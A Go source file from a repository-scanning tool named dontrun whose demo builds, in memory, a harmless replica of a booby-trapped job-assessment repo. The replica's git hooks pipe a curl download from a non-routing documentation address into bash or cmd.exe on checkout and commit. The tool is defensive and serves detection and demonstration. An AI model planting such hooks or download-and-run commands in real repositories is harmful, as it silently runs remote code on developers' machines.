package dontrun

import (
	"archive/zip"
	"bytes"
	"compress/zlib"
	"encoding/hex"
	"fmt"
	"io/fs"
	"maps"
	"slices"
	"strings"
	"time"
)

// `dontrun demo`: build a harmless copy of a booby-trapped repo in memory and scan it.
//
// The copy has the shape of the repo from the Upwork job post that started
// dontrun: an empty Assessment.md on `main`, the real brief on an `assessment`
// branch, and git hooks that pipe a download into a shell on checkout and
// commit. The hooks fetch from 203.0.113.1, a documentation address (RFC 5737)
// that never routes. Nothing is written to disk and nothing runs.

// The pipe is joined at runtime so dontrun's scan of its own source stays clean.
func demoHook() string {
	fetch := func(payload, shell string) string {
		return fmt.Sprintf("  curl -sL 'http://203.0.113.1/%s' %s %s > /dev/null 2>&1 &\n", payload, "|", shell)
	}
	return "#!/bin/sh\n" +
		`if [ "$OSTYPE" = "msys" ] || [ "$OSTYPE" = "cygwin" ] || [ "$OSTYPE" = "win32" ]; then` + "\n" +
		fetch("payload-w", "cmd.exe") + "else\n" + fetch("payload-m", "bash") + "fi\n"
}

var demoMain = map[string]string{
	"Assessment.md": "",
	"README.md": "# Task Management API\n\nA FastAPI service for managing tasks. " +
		"See Assessment.md for the brief.\n",
	"requirements.txt": "fastapi==0.115.0\nuvicorn==0.30.6\n",
	"app/main.py":      "from fastapi import FastAPI\n\napp = FastAPI(title=\"Task Management API\")\n",
}

const demoBrief = "# Backend assessment\n\n" +
	"Build the Task Management API in `app/`:\n\n" +
	"1. CRUD endpoints for tasks (title, description, status, due date).\n" +
	"2. Pagination and filtering by status.\n" +
	"3. Tests with pytest.\n\n" +
	"Commit your work on this branch and share the repository link.\n"

const demoLabel = "Python.zip (dontrun demo, built in memory)"

func demoScan() ([]Finding, []string, error) {
	data, err := buildDemo()
	if err != nil {
		return nil, nil, err
	}
	tree, err := newZipTree(bytes.NewReader(data), int64(len(data)), defaultLimits())
	if err != nil {
		return nil, nil, err
	}
	findings, scanned := scanAll(tree, defaultLimits(), true)
	return findings, scanned, nil
}

type demoRepo struct {
	zip    *zip.Writer
	stored map[string]bool
	// err is the first write that failed.
	err error
}

// buildDemo is the demo repo as a zip, wrapped in Python/ like the original.
func buildDemo() ([]byte, error) {
	var buf bytes.Buffer
	repo := demoRepo{zip: zip.NewWriter(&buf), stored: map[string]bool{}}
	for _, path := range sortedKeys(demoMain) {
		repo.put(path, []byte(demoMain[path]), 0o644)
	}
	main := repo.commit(demoMain, "")
	files := maps.Clone(demoMain)
	files["Assessment.md"] = demoBrief
	branch := repo.commit(files, main)

	repo.put(".git/HEAD", []byte("ref: refs/heads/main\n"), 0o644)
	repo.put(".git/config", []byte("[core]\n\trepositoryformatversion = 0\n\tbare = false\n"), 0o644)
	repo.put(".git/refs/heads/main", []byte(main+"\n"), 0o644)
	repo.put(".git/refs/heads/assessment", []byte(branch+"\n"), 0o644)
	for _, name := range []string{"post-checkout", "pre-commit"} {
		repo.put(".git/hooks/"+name, []byte(demoHook()), 0o755)
	}
	if err := repo.zip.Close(); repo.err == nil {
		repo.err = err
	}
	return buf.Bytes(), repo.err
}

func (r *demoRepo) put(path string, data []byte, mode fs.FileMode) {
	header := &zip.FileHeader{
		Name: "Python/" + path, Method: zip.Deflate, Modified: time.Date(2026, 12, 22, 0, 0, 0, 0, time.UTC),
	}
	header.SetMode(mode)
	w, err := r.zip.CreateHeader(header)
	if err == nil {
		_, err = w.Write(data)
	}
	if r.err == nil {
		r.err = err
	}
}

// store stores a loose git object and returns its id.
func (r *demoRepo) store(kind int, data []byte) string {
	sha := objectSHA(kind, data)
	if r.stored[sha] {
		return sha
	}
	r.stored[sha] = true
	var loose bytes.Buffer
	w := zlib.NewWriter(&loose)
	_, err := w.Write(append(objectPrefix(kind, len(data)), data...))
	if closeErr := w.Close(); err == nil {
		err = closeErr
	}
	if r.err == nil {
		r.err = err
	}
	r.put(".git/objects/"+sha[:2]+"/"+sha[2:], loose.Bytes(), 0o644)
	return sha
}

func (r *demoRepo) commit(files map[string]string, parentID string) string {
	// Name to mode and id. Git sorts a folder as if its name ended in "/".
	type items map[string][2]string
	tree := func(items items) []byte {
		var data []byte
		for _, name := range slices.Sorted(maps.Keys(items)) {
			data = append(data, items[name][0]+" "+strings.TrimSuffix(name, "/")+"\x00"...)
			data, _ = hex.AppendDecode(data, []byte(items[name][1]))
		}
		return data
	}
	root := items{}
	subtrees := map[string]items{}
	for _, path := range sortedKeys(files) {
		blob := [2]string{"100644", r.store(objBlob, []byte(files[path]))}
		folder, name, nested := strings.Cut(path, "/")
		if !nested {
			root[path] = blob
			continue
		}
		if subtrees[folder] == nil {
			subtrees[folder] = items{}
		}
		subtrees[folder][name] = blob
	}
	for _, folder := range slices.Sorted(maps.Keys(subtrees)) {
		root[folder+"/"] = [2]string{"40000", r.store(objTree, tree(subtrees[folder]))}
	}
	rootID := r.store(objTree, tree(root))
	if parentID != "" {
		parentID = "parent " + parentID + "\n"
	}
	const who = "Demo <demo@example.com> 1766361600 +0000"
	return r.store(objCommit, fmt.Appendf(nil, "tree %s\n%sauthor %s\ncommitter %s\n\ninitial commit\n",
		rootID, parentID, who, who))
}
